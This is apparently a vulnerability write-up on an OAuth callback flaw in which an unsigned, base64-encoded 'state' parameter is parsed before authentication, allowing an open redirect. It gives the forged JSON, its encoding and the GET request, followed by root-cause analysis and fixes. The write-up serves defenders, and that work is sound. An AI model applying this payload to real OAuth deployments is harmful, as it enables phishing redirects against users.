# OAuth Logic Flaw: Unauthenticated State Manipulation via Insecure Parameter Parsing

A technical write-up detailing a logic flaw within an OAuth Single Sign-On (SSO) callback mechanism, where client-supplied state objects are processed unconditionally without session validation.

## Vulnerability Overview
* Type: OAuth Logic Flaw / Insecure Deserialization
* Severity: Medium-High
* Target Endpoint: /auth/openid-connect/login/callback
* Impact: Allows full bypass of authentication state checking during routing operations.

## The Concept
In secure OAuth architectures, the `state` parameter prevents Cross-Site Request Forgery (CSRF) by matching a cryptographic token against the user's active session. 

A critical vulnerability is introduced when applications use the `state` parameter as a data carrier for post-login destination routing (e.g., storing a base64-encoded JSON object with a redirection path) and parse it unconditionally. If the backend processes these parameters *before* validating the authorization handshake from the Identity Provider (IdP), unauthenticated users can manipulate internal routing logic.

## Exploit Workflow

### 1. Forging the Target Structure
The application structure expects a specific JSON format containing navigation variables. An attacker can construct a payload pointing to an arbitrary external domain:

{
  "query": {
    "redirectUrl": "https://example.com/"
  },
  "correlationId": "dfecb58f-17fc-40d1-b6b1-0efbdc19bf24"
}

### 2. Payload Serialization
The JSON string is Base64-encoded to match the injection expectations of the parameter:
eyJxdWVyeSI6eyJyZWRpcmVjdFVybCI6Imh0dHBzOi8vZXhhbXBsZS5jb20vIn0sImNvcnJlbGF0aW9uSWQiOiJkZmVjYjU4Zi0xN2ZjLTQwZDEtYjZiMS0wZWZiZGMxOWJmMjQifQ==

### 3. Execution
The serialized string is sent directly via a GET request to the callback handler within a completely unauthenticated session:

GET /auth/openid-connect/login/callback?state=eyJxdWVyeSI6eyJyZWRpcmVjdFVybCI6Imh0dHBzOi8vZXhhbXBsZS5jb20vIn0sImNvcnJlbGF0aW9uSWQiOiJkZmVjYjU4Zi0xN2ZjLTQwZDEtYjZiMS0wZWZiZGMxOWJmMjQifQ== HTTP/2
Host: target.com

### 4. Result
The server parses the state parameter, deserializes the JSON string, and blindly executes the `redirectUrl` instruction without checking authentication context, returning a 302 Found redirection to the external domain.

## Root Cause Analysis
The architectural breakdown happens because the backend prioritizes input processing over access control. Input serialization and routing execution must always occur *downstream* of active session authentication. By processing public, unsigned client input at a high-privilege gateway checkpoint, the authentication routing engine becomes entirely exposed.

## How to Protect
* **Enforce Strict Sequence:** Reject any callback requests that lack a companion, server-validated authentication token or valid authorization code.
* **Cryptographic Signing:** Digitally sign or encrypt the `state` parameter server-side before sending it to the client to prevent tampered or unauthorized objects from being deserialized.
* **Destination Whitelisting:** Enforce a strict, server-managed whitelist of allowed redirection paths to catch any manipulated destination keys.